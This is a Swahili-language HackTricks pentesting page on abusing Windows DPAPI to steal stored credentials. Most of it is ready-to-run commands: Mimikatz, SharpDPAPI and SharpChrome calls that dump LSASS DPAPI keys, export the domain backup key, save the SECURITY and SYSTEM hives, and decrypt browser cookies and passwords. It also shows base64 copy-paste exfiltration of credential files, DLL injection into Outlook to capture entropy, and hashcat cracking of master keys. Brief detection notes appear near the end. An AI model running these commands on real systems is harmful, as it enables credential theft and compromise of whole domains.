# <span class="translation-source-anchor" id="dpapi---extracting-passwords"></span>DPAPI - Kutoa Nywila

{{#include ../../banners/hacktricks-training.md}}



## <span class="translation-source-anchor" id="what-is-dpapi"></span>DPAPI ni nini

Kiolesura cha API cha Ulinzi wa Data (DPAPI) hutumika hasa katika mfumo wa uendeshaji wa Windows kwa ajili ya **usimbaji fiche linganifu wa funguo za faragha zisizolingana**, kwa kutumia siri za mtumiaji au mfumo kama chanzo muhimu cha entropia. Mbinu hii hurahisisha usimbaji fiche kwa wasanidi programu kwa kuwawezesha kusimba data kwa kutumia ufunguo unaotokana na siri za kuingia za mtumiaji au, kwa usimbaji fiche wa mfumo, siri za uthibitishaji wa kikoa cha mfumo, hivyo kuondoa hitaji la wasanidi programu kusimamia ulinzi wa ufunguo wa usimbaji fiche wenyewe.

Njia inayotumika zaidi ya kutumia DPAPI ni kupitia vitendaji vya **`CryptProtectData` na `CryptUnprotectData`** , vinavyoruhusu programu kusimba na kusimbua data kwa kutumia muktadha wa usalama wa mchakato ulioingia kwa sasa. Kwa chaguomsingi, data inaweza kusimbuliwa tu na mtumiaji au muktadha uleule wa mfumo ulioisimba.<sup>[[2]](#references)[[3]](#references)</sup>

Vitendaji hivi pia hupokea **kigezo cha hiari cha entropia** kinachotumiwa wakati wa kusimba na kusimbua. Data iliyolindwa kwa kutumia entropia ya hiari huhitaji thamani hiyohiyo ya entropia ili kusimbuliwa.<sup>[[2]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="users-key-generation"></span>Uzalishaji wa funguo za mtumiaji

DPAPI hutoa thamani maalumu kwa mtumiaji (mara nyingi huitwa **ufunguo tangulizi**) kutoka kwa kitambulisho cha mtumiaji. Jinsi hasa thamani hii inavyotolewa hutegemea akaunti na toleo la mfumo wa uendeshaji. Kwa mfano, Impacket hujaribu njia ya HMAC-SHA1 inayotegemea muhtasari wa SHA-1 wa nenosiri la UTF-16LE, njia nyingine inayotegemea heshi ya MD4/NT ya nenosiri, na njia inayotegemea PBKDF2-SHA256 kwa Watumiaji Waliolindwa. Hii ndiyo sababu zana za kufanya kazi nje ya mtandao mara nyingi zinaweza kutoa nyenzo zinazohitajika kutoka kwa nenosiri la maandishi wazi au heshi ya NT inayopatikana.<sup>[[2]](#references)[[10]](#references)</sup>

Hili linavutia hasa kwa sababu mshambulizi akipata heshi ya nenosiri la mtumiaji, anaweza:

- **Kusimbua data yoyote iliyosimbwa kwa kutumia DPAPI** kwa ufunguo wa mtumiaji huyo bila kuhitaji kuwasiliana na API yoyote
- Kujaribu **kufumbua nenosiri** nje ya mtandao ili kutengeneza ufunguo halali wa DPAPI

DPAPI hudumisha **funguo kuu** moja au zaidi kwa kila mtumiaji badala ya kuunda ufunguo mkuu mpya kwa kila blobu iliyolindwa. Kila ufunguo mkuu una **GUID** (Kitambulisho cha Kipekee cha Ulimwenguni), na blobu iliyosimbwa hurekodi ufunguo mkuu unaoilinda.<sup>[[2]](#references)</sup>

Funguo kuu huhifadhiwa katika saraka ya **`%APPDATA%\Microsoft\Protect\<sid>\<guid>`** , ambapo `{SID}` ni Kitambulisho cha Usalama cha mtumiaji. Faili ya ufunguo mkuu ina nyenzo zilizolindwa kwa **ufunguo tangulizi** wa mtumiaji na, kwa watumiaji wa kikoa, nyenzo za urejeshaji zilizolindwa kwa **ufunguo chelezo wa kikoa**.<sup>[[2]](#references)</sup>

Kumbuka kwamba **ufunguo wa kikoa unaotumiwa kusimba ufunguo mkuu huhifadhiwa kwenye vidhibiti vya kikoa na haubadiliki kamwe**; kwa hiyo, mshambulizi akipata ufikiaji wa kidhibiti cha kikoa, anaweza kupata ufunguo chelezo wa kikoa na kusimbua funguo kuu za watumiaji wote katika kikoa.<sup>[[2]](#references)</sup>

Blobu zilizosimbwa zina **GUID ya ufunguo mkuu** uliotumiwa kusimba data, ndani ya vichwa vyake.

> [!TIP]
> Blobu zilizosimbwa kwa DPAPI huanza na **`01 00 00 00`**

Tafuta funguo kuu:

```bash
Get-ChildItem C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem C:\Users\USER\AppData\Local\Microsoft\Protect
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\{SID}
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\{SID}
```

Hivi ndivyo rundo la Funguo Kuu za mtumiaji linavyoonekana:

![DPAPI ni nini - Uzalishaji wa funguo za watumiaji: Hivi ndivyo kundi la Funguo Kuu za mtumiaji linavyoonekana](<../../images/image (1121).png>)

### <span class="translation-source-anchor" id="machinesystem-key-generation"></span>Uzalishaji wa funguo za mashine/mfumo

Hili ndilo funguo linalotumiwa na mashine kusimba data kwa njia fiche. Linatokana na **siri ya LSA ya DPAPI_SYSTEM**, ambayo ni funguo maalum inayoweza kufikiwa na mtumiaji wa SYSTEM pekee. Funguo hili hutumiwa kusimba kwa njia fiche data inayohitaji kufikiwa na mfumo wenyewe, kama vile vitambulisho vya mashine au siri za mfumo mzima.<sup>[[2]](#references)</sup>

Kumbuka kwamba funguo hizi **hazina nakala rudufu ya kikoa** , kwa hiyo zinaweza kufikiwa kwenye mashine ya ndani pekee:

- **Mimikatz** inaweza kulifikia kwa kutupa siri za LSA kwa kutumia amri: `mimikatz lsadump::secrets`
- Siri hii imehifadhiwa kwenye sajili, kwa hiyo msimamizi anaweza **kurekebisha ruhusa za DACL ili kuifikia**. Njia ya sajili ni: `HKEY_LOCAL_MACHINE\SECURITY\Policy\Secrets\DPAPI_SYSTEM`
- Uchimbaji wa data nje ya mtandao kutoka kwenye hive za sajili pia unawezekana. Kwa mfano, ukiwa msimamizi kwenye kifaa lengwa, hifadhi hive hizo na uzitoe nje:

```cmd
reg save HKLM\SYSTEM C:\Windows\Temp\system.hiv
reg save HKLM\SECURITY C:\Windows\Temp\security.hiv
```

Kisha kwenye kompyuta yako ya uchanganuzi, rejesha siri ya LSA ya DPAPI_SYSTEM kutoka kwenye hive hizo na uitumie kusimbua blob za DPAPI za upeo wa mashine (kwa mfano, vitambulisho vya programu vilivyolindwa na mashine au wasifu wa Wi-Fi):

```text
mimikatz lsadump::secrets /system:C:\path\system.hiv /security:C:\path\security.hiv
# Look for the DPAPI_SYSTEM secret in the output
```

Mfano mahususi wa Veeam wa DPAPI:

{{#ref}}
../../network-services-pentesting/pentesting-veeam-backup-and-replication.md
{{#endref}}

### <span class="translation-source-anchor" id="protected-data-by-dpapi"></span>Data Iliyolindwa na DPAPI

Miongoni mwa data binafsi zinazolindwa na DPAPI ni:

- Vitambulisho vya Windows
- Manenosiri na data ya kujaza kiotomatiki ya Internet Explorer na Google Chrome
- Manenosiri ya akaunti za barua pepe na FTP za ndani za programu kama Outlook na Windows Mail
- Manenosiri ya folda zinazoshirikiwa, rasilimali, mitandao isiyotumia waya na Windows Vault, yakiwemo funguo za usimbaji fiche
- Manenosiri ya miunganisho ya kompyuta za mbali, .NET Passport, na funguo za faragha za madhumuni mbalimbali ya usimbaji fiche na uthibitishaji
- Manenosiri ya mtandao yanayodhibitiwa na Credential Manager na data binafsi katika programu zinazotumia CryptProtectData, kama vile Skype, MSN Messenger na nyinginezo
- Blob zilizosimbwa kwa njia fiche ndani ya sajili
- ...

Data inayolindwa na mfumo inajumuisha:
- Manenosiri ya Wi-Fi
- ...

Manenosiri ya kazi zilizoratibiwa ni suala tofauti la siri za LSA. Kazi iliyosajiliwa kwa [aina ya kuingia kwa nenosiri](https://learn.microsoft.com/en-us/windows/win32/api/taskschd/ne-taskschd-task_logon_type) inaweza kuhifadhi nenosiri kwa ajili ya urejeshaji wa msimamizi wa ndani/SYSTEM; kazi ya S4U au tokeni shirikishi haithibitishi kwamba nenosiri lilihifadhiwa. Mkuu wa kazi na aina yake ya kuingia ni viashiria thabiti zaidi kuliko jina la mtumiaji wa kuendeshea kazi pekee.

### <span class="translation-source-anchor" id="master-key-extraction-options"></span>Chaguo za kutoa funguo kuu

- Ikiwa mtumiaji ana haki za msimamizi wa kikoa, anaweza kufikia **ufunguo wa chelezo wa kikoa** ili kusimbua funguo kuu za watumiaji wote katika kikoa:

```bash
# Mimikatz
lsadump::backupkeys /system:<DOMAIN CONTROLLER> /export

# SharpDPAPI
SharpDPAPI.exe backupkey [/server:SERVER.domain] [/file:key.pvk]
```

- Kwa haki za msimamizi wa ndani, inawezekana **kufikia kumbukumbu ya LSASS** ili kutoa funguo kuu za DPAPI za watumiaji wote walioingia na ufunguo wa SYSTEM.

```bash
# Mimikatz
mimikatz sekurlsa::dpapi
```

- Ikiwa mtumiaji ana haki za msimamizi wa ndani, anaweza kufikia **siri ya DPAPI_SYSTEM ya LSA** ili kusimbua funguo kuu za mashine:

```bash
# Mimikatz
lsadump::secrets /system:DPAPI_SYSTEM /export
```

- Ikiwa nenosiri au heshi ya NTLM ya mtumiaji inajulikana, unaweza **kusimbua funguo kuu za mtumiaji moja kwa moja**:

```bash
# Mimikatz
dpapi::masterkey /in:<C:\PATH\MASTERKEY_LOCATON> /sid:<USER_SID> /password:<USER_PLAINTEXT> /protected

# SharpDPAPI
SharpDPAPI.exe masterkeys /password:PASSWORD
```

- Ikiwa uko ndani ya kipindi kama mtumiaji, inawezekana kuiomba DC **ufunguo wa chelezo wa kusimbua funguo kuu kwa kutumia RPC**. Ikiwa wewe ni msimamizi wa ndani na mtumiaji ameingia, unaweza **kuiba tokeni ya kipindi chake** kwa hili:

```bash
# Mimikatz
dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc

# SharpDPAPI
SharpDPAPI.exe masterkeys /rpc
```


## <span class="translation-source-anchor" id="list-vault"></span>Orodhesha Vault

```bash
# From cmd
vaultcmd /listcreds:"Windows Credentials" /all

# From mimikatz
mimikatz vault::list
```

## <span class="translation-source-anchor" id="access-dpapi-encrypted-data"></span>Fikia data iliyosimbwa kwa njia fiche ya DPAPI

### <span class="translation-source-anchor" id="find-dpapi-encrypted-data"></span>Tafuta data iliyosimbwa kwa njia fiche ya DPAPI

Faili za kawaida za watumiaji **zilizolindwa** ziko katika:

- `C:\Users\username\AppData\Roaming\Microsoft\Protect\*`
- `C:\Users\username\AppData\Roaming\Microsoft\Credentials\*`
- `C:\Users\username\AppData\Roaming\Microsoft\Vault\*`
- Pia jaribu kubadilisha `\Roaming\` kuwa `\Local\` katika njia zilizo hapo juu.

Mifano ya uorodheshaji:

```bash
dir /a:h C:\Users\username\AppData\Local\Microsoft\Credentials\
dir /a:h C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

[**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI) inaweza kupata blobs zilizosimbwa kwa njia fiche za DPAPI katika mfumo wa faili, sajili na blobs za B64:<sup>[[12]](#references)</sup>

```bash
# Search blobs in the registry
search /type:registry [/path:HKLM] # Search complete registry by default

# Search blobs in folders
search /type:folder /path:C:\path\to\folder
search /type:folder /path:C:\Users\username\AppData\

# Search a blob inside a file
search /type:file /path:C:\path\to\file

# Search a blob inside B64 encoded data
search /type:base64 [/base:<base64 string>]
```

Kumbuka kuwa [**SharpChrome**](https://github.com/GhostPack/SharpDPAPI) (kutoka hazina hiyo hiyo) inaweza kutumika kusimbua data nyeti kama vile vidakuzi kwa kutumia DPAPI.<sup>[[12]](#references)</sup>

#### <span class="translation-source-anchor" id="chromiumedgeelectron-quick-recipes-sharpchrome"></span>Mapishi ya haraka ya Chromium/Edge/Electron (SharpChrome)

- Mtumiaji wa sasa, usimbuaji fiche shirikishi wa vitambulisho vya kuingia/vidakuzi vilivyohifadhiwa (hufanya kazi hata kwa vidakuzi vya Chrome 127+ vilivyofungwa kwenye programu, kwa sababu ufunguo wa ziada hupatikana kutoka kwa Kidhibiti cha Kitambulisho cha mtumiaji unapoendesha katika muktadha wa mtumiaji):

```cmd
SharpChrome logins  /browser:edge  /unprotect
SharpChrome cookies /browser:chrome /format:csv /unprotect
```

- Uchambuzi wa nje ya mtandao unapokuwa na faili pekee. Kwanza toa ufunguo wa hali ya AES kutoka kwa "Local State" ya wasifu, kisha uutumie kusimbua hifadhidata ya vidakuzi:

```cmd
# Dump the AES state key from Local State (DPAPI will be used if running as the user)
SharpChrome statekeys /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Local State" /unprotect
# Copy the hex state key value (e.g., "48F5...AB") and pass it to cookies
SharpChrome cookies /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Default\Cookies" /statekey:48F5...AB /format:json
```

- Uchunguzi wa haraka wa kikoa kizima/kwa mbali unapokuwa na ufunguo wa chelezo wa kikoa wa DPAPI (PVK) na haki za msimamizi kwenye mashine lengwa:

```cmd
SharpChrome cookies /server:HOST01 /browser:edge /pvk:BASE64
SharpChrome logins  /server:HOST01 /browser:chrome /pvk:key.pvk
```

- Ikiwa una ufunguo wa awali/ufunguo wa kitambulisho wa DPAPI wa mtumiaji (kutoka LSASS), unaweza kuruka kuvunja nenosiri na kusimbua data ya wasifu moja kwa moja:

```cmd
# For SharpChrome use /prekey; for SharpDPAPI use /credkey
SharpChrome cookies /browser:edge /prekey:SHA1_HEX
SharpDPAPI.exe credentials /credkey:SHA1_HEX
```

Vidokezo
- Matoleo mapya zaidi ya Chrome/Edge yanaweza kuhifadhi vidakuzi fulani kwa kutumia usimbaji fiche wa "App-Bound". Usimbuaji fiche wa nje ya mtandao wa vidakuzi hivyo mahususi hauwezekani bila ufunguo wa ziada wa App-Bound; endesha SharpChrome katika muktadha wa mtumiaji lengwa ili kuupata kiotomatiki. Tazama chapisho la blogu ya usalama ya Chrome lililorejelewa hapa chini.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="access-keys-and-data"></span>Fikia funguo na data

- **Tumia SharpDPAPI** kupata vitambulisho kutoka kwa faili zilizosimbwa kwa DPAPI katika kipindi cha sasa:

```bash
# Decrypt user data
## Note that 'triage' is like running credentials, vaults, rdg and certificates
SharpDPAPI.exe [credentials|vaults|rdg|keepass|certificates|triage] /unprotect

# Decrypt machine data
SharpDPAPI.exe machinetriage 
```

- **Pata maelezo ya vitambulisho** kama vile data iliyosimbwa na guidMasterKey.<sup>[[3]](#references)</sup>

```bash
mimikatz dpapi::cred /in:C:\Users\<username>\AppData\Local\Microsoft\Credentials\28350839752B38B238E5D56FDD7891A7

[...]
guidMasterKey      : {3e90dd9e-f901-40a1-b691-84d7f647b8fe}
[...]
pbData             : b8f619[...snip...]b493fe
[..]
```

- **Fikia funguo kuu**:

Fungua usimbaji wa ufunguo mkuu wa mtumiaji kwa kutumia **ufunguo chelezo wa kikoa** kupitia RPC:
```bash
# Mimikatz
dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc

# SharpDPAPI
SharpDPAPI.exe masterkeys /rpc
```

Zana ya **SharpDPAPI** pia inatumia hoja hizi kwa ajili ya kufungua usimbaji wa funguo kuu (kumbuka kuwa unaweza kutumia `/rpc` kupata ufunguo chelezo wa kikoa, `/password` kutumia nenosiri lisilosimbwa, au `/pvk` kubainisha faili ya ufunguo binafsi wa kikoa cha DPAPI...):<sup>[[12]](#references)</sup>

```
/target:FILE/folder     -   triage a specific masterkey, or a folder full of masterkeys (otherwise triage local masterkeys)
/pvk:BASE64...          -   use a base64'ed DPAPI domain private key file to first decrypt reachable user masterkeys
/pvk:key.pvk            -   use a DPAPI domain private key file to first decrypt reachable user masterkeys
/password:X             -   decrypt the target user's masterkeys using a plaintext password (works remotely)
/ntlm:X                 -   decrypt the target user's masterkeys using a NTLM hash (works remotely)
/credkey:X              -   decrypt the target user's masterkeys using a DPAPI credkey (domain or local SHA1, works remotely)
/rpc                    -   decrypt the target user's masterkeys by asking domain controller to do so
/server:SERVER          -   triage a remote server, assuming admin access
/hashes                 -   output usermasterkey file 'hashes' in JTR/Hashcat format (no decryption)
```

- **Fungua usimbaji wa data kwa kutumia ufunguo mkuu**:

```bash
# Mimikatz
dpapi::cred /in:C:\path\to\encrypted\file /masterkey:<MASTERKEY>

# SharpDPAPI
SharpDPAPI.exe /target:<FILE/folder> /ntlm:<NTLM_HASH>
```

Zana ya **SharpDPAPI** pia inatumia hoja hizi kufungua usimbaji wa `credentials|vaults|rdg|keepass|triage|blob|ps` (kumbuka kuwa unaweza kutumia `/rpc` kupata ufunguo chelezo wa kikoa, `/password` kutumia nenosiri lisilosimbwa, `/pvk` kubainisha faili ya ufunguo binafsi wa kikoa cha DPAPI, `/unprotect` kutumia kipindi cha mtumiaji wa sasa...):<sup>[[12]](#references)</sup>

```
Decryption:
/unprotect          -   force use of CryptUnprotectData() for 'ps', 'rdg', or 'blob' commands
/pvk:BASE64...      -   use a base64'ed DPAPI domain private key file to first decrypt reachable user masterkeys
/pvk:key.pvk        -   use a DPAPI domain private key file to first decrypt reachable user masterkeys
/password:X         -   decrypt the target user's masterkeys using a plaintext password (works remotely)
/ntlm:X             -   decrypt the target user's masterkeys using a NTLM hash (works remotely)
/credkey:X          -   decrypt the target user's masterkeys using a DPAPI credkey (domain or local SHA1, works remotely)
/rpc                -   decrypt the target user's masterkeys by asking domain controller to do so
GUID1:SHA1 ...      -   use a one or more GUID:SHA1 masterkeys for decryption
/mkfile:FILE        -   use a file of one or more GUID:SHA1 masterkeys for decryption

Targeting:
/target:FILE/folder -   triage a specific 'Credentials','.rdg|RDCMan.settings', 'blob', or 'ps' file location, or 'Vault' folder
/server:SERVER      -   triage a remote server, assuming admin access
                        Note: must use with /pvk:KEY or /password:X
                        Note: not applicable to 'blob' or 'ps' commands
```

- Kutumia prekey/credkey ya DPAPI moja kwa moja (hakuna nenosiri linalohitajika)

Ikiwa unaweza kutoa nakala ya LSASS, Mimikatz mara nyingi hufichua ufunguo wa DPAPI wa kila kipindi cha kuingia, unaoweza kutumiwa kufungua usimbaji wa funguo kuu za mtumiaji bila kujua nenosiri lisilosimbwa. Pitisha thamani hii moja kwa moja kwenye zana:

```cmd
# SharpDPAPI accepts the "credkey" (domain or local SHA1)
SharpDPAPI.exe triage /credkey:SHA1_HEX

# SharpChrome accepts the same value as a "prekey"
SharpChrome logins /browser:edge /prekey:SHA1_HEX
```


- Fungua usimbaji wa data kwa kutumia **kipindi cha mtumiaji wa sasa**:

```bash
# Mimikatz
dpapi::blob /in:C:\path\to\encrypted\file /unprotect

# SharpDPAPI
SharpDPAPI.exe blob /target:C:\path\to\encrypted\file /unprotect
```

---

### <span class="translation-source-anchor" id="offline-decryption-with-impacket-dpapipy"></span>Kufungua usimbaji nje ya mtandao kwa kutumia Impacket dpapi.py

Ikiwa una SID na nenosiri la mtumiaji mhanga (au heshi ya NT), unaweza kufungua usimbaji wa funguo kuu za DPAPI na blob za Kidhibiti cha Vitambulisho nje ya mtandao kabisa kwa kutumia dpapi.py ya Impacket.<sup>[[10]](#references)[[11]](#references)</sup>

- Tambua vibaki kwenye diski:
  - Blob ya/blobi za Kidhibiti cha Vitambulisho: %APPDATA%\Microsoft\Credentials\<hex>
  - Ufunguo mkuu unaolingana: %APPDATA%\Microsoft\Protect\<SID>\{GUID}

- Ikiwa zana ya kuhamisha faili haitumiki vizuri, badilisha faili kuwa base64 kwenye kifaa lengwa kisha nakili matokeo:

```powershell
# Base64-encode files for copy/paste exfil
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Credentials\C8D69E...B9"))
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Protect\<SID>\556a2412-1275-4ccf-b721-e6a0b4f90407"))
```

- Fungua usimbaji wa ufunguo mkuu kwa SID na nenosiri/heshi ya mtumiaji:

```bash
# Plaintext password
python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \
  -sid S-1-5-21-1111-2222-3333-1107 -password 'UserPassword!'

# Or with NT hash
python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \
  -sid S-1-5-21-1111-2222-3333-1107 -key 0x<NTLM_HEX>
```

- Tumia ufunguo mkuu ambao usimbaji wake umefunguliwa kufungua usimbaji wa blob ya kitambulisho:

```bash
python3 dpapi.py credential -file C8D69EBE9A43E9DEBF6B5FBD48B521B9 -key 0x<MASTERKEY_HEX>
# Expect output like: Type=CRED_TYPE_DOMAIN_PASSWORD; Target=Domain:target=DOMAIN
# Username=<user> ; Password=<cleartext>
```

Mtiririko huu wa kazi mara nyingi hurejesha vitambulisho vya kikoa vilivyohifadhiwa na programu zinazotumia Kidhibiti cha Vitambulisho cha Windows, ikijumuisha akaunti za msimamizi (kwa mfano, `*_adm`).

---

### <span class="translation-source-anchor" id="handling-optional-entropy-third-party-entropy"></span>Kushughulikia Entropia ya Hiari ("Entropia ya Mtu wa Tatu")

Baadhi ya programu hupitisha thamani ya ziada ya **entropia** kwa `CryptProtectData`. Bila thamani hii, blob haiwezi kufunguliwa usimbaji, hata kama ufunguo mkuu sahihi unajulikana. Kwa hiyo, kupata entropia ni muhimu ili kulenga vitambulisho vilivyolindwa kwa njia hii (kwa mfano, Microsoft Outlook na baadhi ya wateja wa VPN).

[**EntropyCapture**](https://github.com/SpecterOps/EntropyCapture) (2022) ni DLL ya hali ya mtumiaji inayoweka ndoano kwenye vitendaji vya DPAPI ndani ya mchakato lengwa na kurekodi kwa uwazi entropia yoyote ya hiari inayotolewa. Kuendesha EntropyCapture katika hali ya **kuingiza DLL** dhidi ya michakato kama vile `outlook.exe` au `vpnclient.exe` kutatoa faili inayohusisha kila bafa ya entropia na mchakato uliopiga simu pamoja na blob. Entropy iliyokamatwa inaweza baadaye kutolewa kwa **SharpDPAPI** (`/entropy:`) au **Mimikatz** (`/entropy:<file>`) ili kusimbua data.<sup>[[6]](#references)</sup>

```powershell
# Inject EntropyCapture into the current user's Outlook
InjectDLL.exe -pid (Get-Process outlook).Id -dll EntropyCapture.dll

# Later decrypt a credential blob that required entropy
SharpDPAPI.exe blob /target:secret.cred /entropy:entropy.bin /ntlm:<hash>
```


### <span class="translation-source-anchor" id="cracking-masterkeys-offline-hashcat--dpapisnoop"></span>Kuvunja masterkey nje ya mtandao (Hashcat na DPAPISnoop)

Microsoft ilianzisha umbizo la masterkey la **muktadha wa 3** kuanzia Windows 10 v1607 (2016). `hashcat` v6.2.6 (Desemba 2023) iliongeza modi za hash **22100** (DPAPI masterkey v1 muktadha ), **22101** (muktadha wa 1) na **22102** (muktadha wa 3), zinazowezesha kuvunja nywila za watumiaji kwa kutumia GPU moja kwa moja kutoka kwenye faili la masterkey. Kwa hiyo, washambuliaji wanaweza kutekeleza mashambulizi ya orodha ya maneno au ya kujaribu nywila zote bila kuwasiliana na mfumo lengwa.<sup>[[7]](#references)</sup>

`DPAPISnoop` (2024) hujiendesha yenyewe katika mchakato huu:

```bash
# Parse a whole Protect folder, generate hashcat format and crack
DPAPISnoop.exe masterkey-parse C:\Users\bob\AppData\Roaming\Microsoft\Protect\<sid> --mode hashcat --outfile bob.hc
hashcat -m 22102 bob.hc wordlist.txt -O -w4
```

Zana hii pia inaweza kuchanganua blob za Credential na Vault, kuzisimbua kwa kutumia funguo zilizovunjwa na kusafirisha nywila za maandishi wazi.<sup>[[8]](#references)</sup>


### <span class="translation-source-anchor" id="access-other-machine-data"></span>Kufikia data ya mashine nyingine

Katika **SharpDPAPI na SharpChrome** unaweza kubainisha chaguo la **`/server:HOST`** ili kufikia data ya mashine ya mbali. Bila shaka, unahitaji kuwa na uwezo wa kufikia mashine hiyo, na mfano ufuatao unadhania kuwa **ufunguo wa usimbaji fiche wa chelezo ya kikoa unajulikana**:

```bash
SharpDPAPI.exe triage /server:HOST /pvk:BASE64
SharpChrome cookies /server:HOST /pvk:BASE64
```

### <span class="translation-source-anchor" id="ssrs-report-server-database-connection"></span>Muunganisho wa hifadhidata ya seva ya ripoti ya SSRS

Kwenye seva pangishi ya SQL Server Reporting Services (SSRS), `RSReportServer.config` inaweza kuwa na `<Dsn>` iliyosimbwa kwa hifadhidata ya seva ya ripoti.<sup>[[15]](#references)</sup> SSRS hulinda mipangilio hii ya muunganisho kwa **ufunguo wa kiwango cha mashine ya ndani**; hati tambulishi za vyanzo vya data vya ripoti za nje badala yake husimbwa katika hifadhidata ya seva ya ripoti kwa kutumia ufunguo wake linganifu.<sup>[[14]](#references)</sup>

Katika kisa kilichoripotiwa, mshambuliaji alitoa `Dsn` na kujaribu kusimbua baiti zake zilizofasiliwa kutoka Base64 kwa kutumia `ProtectedData.Unprotect` na wigo wa `LocalMachine`.<sup>[[13]](#references)</sup>

Ukiwa na ruhusa ya kusoma faili ya usanidi ya SSRS kwenye mashine iliyoilinda, tafuta njia halisi ya mfano wa huduma na ukague thamani hiyo. Njia ya mfano ni ya SSRS 2017 na matoleo ya baadaye; ulinzi wa kiwango cha mashine hauhitaji muktadha wa akaunti ya huduma ya SSRS.<sup>[[14]](#references)[[15]](#references)</sup>

```powershell
$path = 'C:\Program Files\Microsoft SQL Server Reporting Services\SSRS\ReportServer\rsreportserver.config'
$config = Get-Content $path -Raw
$b64 = [regex]::Match($config, '<Dsn>([^<]+)</Dsn>').Groups[1].Value
$blob = [Convert]::FromBase64String($b64)
$plain = [Security.Cryptography.ProtectedData]::Unprotect($blob, $null, 'LocalMachine')
[Text.Encoding]::UTF8.GetString($plain)
```

`Dsn` ikiwa tupu au haipo, njia hii haina chochote cha kusimbua.<sup>[[15]](#references)</sup> Mfuatano wa muunganisho uliosimbuliwa **sio** lazima uwe na nywila inayoweza kutumiwa tena: SSRS inaweza kutumia akaunti yake ya huduma, au akaunti ya kikoa iliyosanidiwa inaweza kuwa na mipangilio tofauti ya `LogonUser`, `LogonDomain` na `LogonCred`.<sup>[[15]](#references)</sup> Kunakili tu thamani iliyosimbwa kwenye mashine nyingine hakuipi mashine hiyo ufunguo wa ulinzi wa seva pangishi asili.<sup>[[14]](#references)</sup>

Kwa njia nyingine za kufikia SQL Server, tazama [majaribio ya kupenya ya MSSQL](../../network-services-pentesting/pentesting-mssql-microsoft-sql-server/).

## <span class="translation-source-anchor" id="other-tools"></span>Zana nyingine

### HEKATOMB

[**HEKATOMB**](https://github.com/Processus-Thief/HEKATOMB) ni zana inayowezesha kiotomatiki utoaji wa watumiaji na kompyuta wote kutoka kwenye saraka ya LDAP na utoaji wa ufunguo wa chelezo wa kidhibiti cha kikoa kupitia RPC. Kisha hati hii itatafuta anwani za IP za kompyuta zote na kutekeleza smbclient kwenye kompyuta zote ili kupata blob zote za DPAPI za watumiaji wote na kusimbua kila kitu kwa kutumia ufunguo wa chelezo wa kikoa.

`python3 hekatomb.py -hashes :ed0052e5a66b1c8e942cc9481a50d56 DOMAIN.local/administrator@10.0.0.1 -debug -dnstcp`

Kwa kutumia orodha ya kompyuta zilizotolewa kutoka LDAP unaweza kupata kila mtandao mdogo, hata kama hukuijua !

### DonPAPI 2.x (2024-05)

[**DonPAPI**](https://github.com/login-securite/DonPAPI) inaweza kutupa siri zinazolindwa na DPAPI kiotomatiki. Toleo la 2.x lilileta:<sup>[[9]](#references)</sup>

* Ukusanyaji sambamba wa blob kutoka kwa mamia ya seva pangishi
* Uchanganuzi wa masterkey za **muktadha wa 3** na muunganisho wa kiotomatiki wa kuvunja nenosiri kwa Hashcat
* Usaidizi wa vidakuzi vilivyosimbwa kwa njia fiche vya Chrome “App-Bound” (tazama sehemu inayofuata)
* Hali mpya ya **`--snapshot`** ya kupiga kura mara kwa mara kwenye endpoint na kulinganisha blob zilizoundwa hivi karibuni 

### DPAPISnoop

[**DPAPISnoop**](https://github.com/Leftp/DPAPISnoop) ni kichanganuzi cha C# cha faili za masterkey/credential/vault kinachoweza kutoa miundo ya Hashcat/JtR na, kwa hiari, kuanzisha uvunjaji wa nenosiri kiotomatiki. Kinaunga mkono kikamilifu miundo ya masterkey za mashine na mtumiaji hadi Windows 11 24H1.<sup>[[8]](#references)</sup>


## <span class="translation-source-anchor" id="common-detections"></span>Ugunduzi wa kawaida

- Ufikiaji wa faili katika `C:\Users\*\AppData\Roaming\Microsoft\Protect\*`, `C:\Users\*\AppData\Roaming\Microsoft\Credentials\*` na saraka nyingine zinazohusiana na DPAPI.
    - Hasa kutoka kwa hifadhi ya mtandao kama vile **C$** au **ADMIN$**.
- Matumizi ya **Mimikatz**, **SharpDPAPI** au zana zinazofanana kufikia kumbukumbu ya LSASS au kutupa masterkey.
- Tukio **4662**: *Operesheni ilifanywa kwenye kitu* – linaweza kuhusishwa na ufikiaji wa kitu cha **`BCKUPKEY`** .
- Tukio **4673/4674** wakati mchakato unapoomba *SeTrustedCredManAccessPrivilege* (Kidhibiti cha Hati za Utambulisho)

---
### <span class="translation-source-anchor" id="2023-2025-vulnerabilities--ecosystem-changes"></span>Athari za kiusalama na mabadiliko ya mfumo ikolojia ya 2023–2025

* **CVE-2023-36004 – Udanganyifu wa Windows DPAPI Secure Channel** (Novemba 2023). Mshambulizi mwenye ufikiaji wa mtandao angeweza kumhadaa mwanachama wa kikoa apate ufunguo hasidi wa chelezo wa DPAPI, na hivyo kuruhusu usimbuaji wa masterkey za mtumiaji. Ilirekebishwa katika sasisho limbikizi la Novemba 2023 – wasimamizi wanapaswa kuhakikisha kuwa vidhibiti vya kikoa na vituo vya kazi vimesakinishiwa masasisho yote.<sup>[[4]](#references)</sup>
